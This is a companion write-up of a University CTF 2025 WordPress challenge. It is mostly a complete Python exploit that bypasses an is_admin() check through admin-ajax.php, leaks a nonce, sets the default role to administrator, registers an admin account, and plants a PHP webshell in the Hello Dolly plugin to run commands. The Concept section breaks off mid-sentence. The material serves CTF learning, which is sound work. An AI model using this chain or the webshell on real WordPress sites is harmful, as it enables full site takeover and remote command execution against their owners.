# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7AD3362BCFA07015`
> Repository: hackthebox/university-ctf-2025
> Original path: web/silentsnow/README.md
> Source: https://github.com/hackthebox/university-ctf-2025/blob/9b92e41b064dcb366cb530282f6cd6bcb5e95522/web/silentsnow/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** University CTF 2025
**Difficulty:** 

## Description

Silent Snow 2nd December 2025 Prepared By: dimasmaulana Challenge Author(s): dimasmaulana Difficulty: very easy

## Concept

The vulnerability lies in the admin_page method and how is_admin() works. 1. is_admin() Bypass: The is_admin() function in WordPress checks if the requested URL is an administrative page (i.e., part of /wp-admin/). It does not check if the user is authenticated as an administrator. By accessing /wp-admin/admin-ajax.php?settings=1, an attacker can satisfy the is_admin() check because the request is within the /wp-admin/ path. 2. Nonce Leak: Since admin_page renders the settings form when accessed, and we can access it unauthenticated via the method above, we can extract the valid my_plugin_nonce from the response HTML. 3. Arbitrary Option Update: The code uses update_option($_POST['my_plugin_

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- PHP
- WordPress Structure & Internals
- HTTP Request Manipulation
- Code Analysis

## Tools

python, file

## Phases

### exploitation: Exploitation Script

The following Python script implements the attack:

```python
import httpx
import asyncio
import re
import random
import string

URL = "http://localhost:1337"

class API:
    def __init__(self, url=URL) -> None:
        self.c = httpx.AsyncClient(base_url=url)
        
    async def get_nonce(self):
        # Access admin-ajax.php to bypass is_admin() and get the nonce
        res = await self.c.get("/wp-admin/admin-ajax.php?settings=1")
        return re.search("name=\"my_plugin_nonce\" value=\"(.*?)\"", res.text).group(1)

    async def settings(self, my_plugin_action, mode, nonce):
        # Arbitrary Option Update
        request = await self.c.post("/wp-admin/admin-ajax.php", 
            params={"settings": "1"}, 
            data={"my_plugin_action": my_plugin_action, "my_plugin_nonce": nonce, "mode": mode},
        )
        return request

    async def wp_register(self, username, email):
        # Register user (becomes Admin due to default_role change)
        # Plugin auto-logs us in
        request = await self.c.post("/wp-login.php?action=register", 
            data={"user_login": username, "user_email": email, "wp-submit": "Register"},
        )
        return request
    
    async def edit_hello_dolly_code(self, code):
        # Get nonce for plugin editor
        res = await self.c.get("/wp-admin/plugin-editor.php?file=hello.php&plugin=hello.php")
        
        match = re.search(r'name="nonce" value="([^"]+)"', res.text)
        if not match:
             match = re.search(r'value="([^"]+)" name="nonce"', res.text)
        
        nonce = match.group(1)
        
        # Inject code
        res = await self.c.post("/wp-admin/plugin-editor.php", data={
            "_wpnonce": nonce,
            "nonce": nonce,
            "_wp_http_referer": "/wp-admin/plugin-editor.php?file=hello.php&plugin=hello.php",
            "newcontent": code,
            "action": "update",
            "file": "hello.php",
            "plugin": "hello.php",
            "submit": "Update File"
        })
        return res

async def main():
    api = API()
    print("[*] Getting nonce...")
    nonce = await api.get_nonce()
    print(f"[*] Nonce: {nonce}")

    print("[*] Enabling user registration...")
    await api.settings("users_can_register", "1", nonce)
    
    print("[*] Setting default role to administrator...")
    await api.settings("default_role", "administrator", nonce)

    username = ''.join(random.choices(string.ascii_lowercase, k=8))
    email = f"{username}@example.com"
    print(f"[*] Registering admin user: {username}")
    await api.wp_register(username, email)
    
    payload = """<?php
/**
 * Plugin Name: Hello Dolly
 */
if (isset($_GET['cmd'])) {
    system($_GET['cmd']);
}
"""
    print("[*] Injecting webshell into Hello Dolly...")
    await api.edit_hello_dolly_code(payload)
    
    print("[*] Executing command...")
    res = await api.c.get("/wp-content/plugins/hello.php", params={"cmd": "cat /flag.txt"})
    print(f"[*] Flag: {res.text.strip()}")

if __name__ == "__main__":
    asyncio.run(main())
```

## Source

- Repository: `hackthebox/university-ctf-2025`
- Path: `web/silentsnow/README.md`
- Commit: `9b92e41b064dcb366cb530282f6cd6bcb5e95522`
- URL: https://github.com/hackthebox/university-ctf-2025/blob/9b92e41b064dcb366cb530282f6cd6bcb5e95522/web/silentsnow/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
